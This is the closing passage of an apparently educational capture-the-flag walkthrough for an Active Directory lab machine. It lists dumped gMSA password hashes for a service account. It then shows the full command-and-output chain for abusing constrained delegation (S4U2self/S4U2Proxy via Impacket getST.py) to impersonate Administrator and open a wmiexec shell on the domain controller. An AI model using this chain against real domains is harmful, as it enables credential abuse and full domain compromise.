svc_int$:::bf23b00385a7e87008cd1ba9520fbf8a
svc_int$:aes256-cts-hmac-sha1-96:d4bfb96d2b9ea834365af32a3eb43fdc1e0d739bf9e1ce42598603101c3c4adf
svc_int$:aes128-cts-hmac-sha1-96:7cba57d1c518d2640ca828f19fc728ed
```

**ans:** `AllowedToDelegate`

### Root Flag

**Submit the flag located on the administrator user's desktop.**

Sync the clock to the DC, request a service ticket impersonating `Administrator` via S4U2self/S4U2Proxy using the `svc_int$` gMSA hash, and connect with `wmiexec.py -k`:

```bash
❯ sudo timedatectl set-ntp false
❯ sudo ntpdate 10.129.95.154
2027-01-01 13:38:25.210181 (+0100) +28800.575830 +/- 0.084645 10.129.95.154 s1 no-leap
CLOCK: time stepped by 28800.575830
❯ getST.py -spn WWW/dc.intelligence.htb -impersonate Administrator intelligence.htb/svc_int -hashes :bf23b00385a7e87008cd1ba9520fbf8a
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[-] CCache file is not found. Skipping...
[*] Getting TGT for user
[*] Impersonating Administrator
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Saving ticket in Administrator@WWW_dc.intelligence.htb@INTELLIGENCE.HTB.ccache
❯ ls
Administrator@WWW_dc.intelligence.htb@INTELLIGENCE.HTB.ccache  COPYING  gMSADumper.py  __init__.py  README.md  requirements.txt
❯ export KRB5CCNAME=Administrator@WWW_dc.intelligence.htb@INTELLIGENCE.HTB.ccache
❯ echo "10.129.95.154 dc.intelligence.htb" | sudo tee -a /etc/hosts
10.129.95.154 dc.intelligence.htb
```

```console
❯ wmiexec.py -k -no-pass dc.intelligence.htb
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] SMBv3.0 dialect used
[!] Launching semi-interactive shell - Careful what you execute
[!] Press help for extra shell commands
C:\>dir
 Volume in drive C has no label.
 Volume Serial Number is E3EF-EBBD

 Directory of C:\

04/18/2021  04:52 PM    <DIR>          inetpub
04/18/2021  04:50 PM    <DIR>          IT
06/29/2021  01:30 PM             5,510 License.txt
04/18/2021  04:38 PM    <DIR>          PerfLogs
04/18/2021  04:23 PM    <DIR>          Program Files
04/18/2021  04:21 PM    <DIR>          Program Files (x86)
04/18/2021  05:20 PM    <DIR>          Users
01/01/2027  04:42 AM    <DIR>          Windows
               1 File(s)          5,510 bytes
               7 Dir(s)   5,914,697,728 bytes free

C:\>cd Users
C:\Users>cd Administrator
C:\Users\Administrator>cd Desktop
C:\Users\Administrator\Desktop>dir
 Volume in drive C has no label.
 Volume Serial Number is E3EF-EBBD

 Directory of C:\Users\Administrator\Desktop

04/18/2021  04:51 PM    <DIR>          .
04/18/2021  04:51 PM    <DIR>          ..
12/31/2026  11:22 AM                34 root.txt
               1 File(s)             34 bytes
               2 Dir(s)   5,913,649,152 bytes free

C:\Users\Administrator\Desktop>type root.txt
9eb0…8afa
```
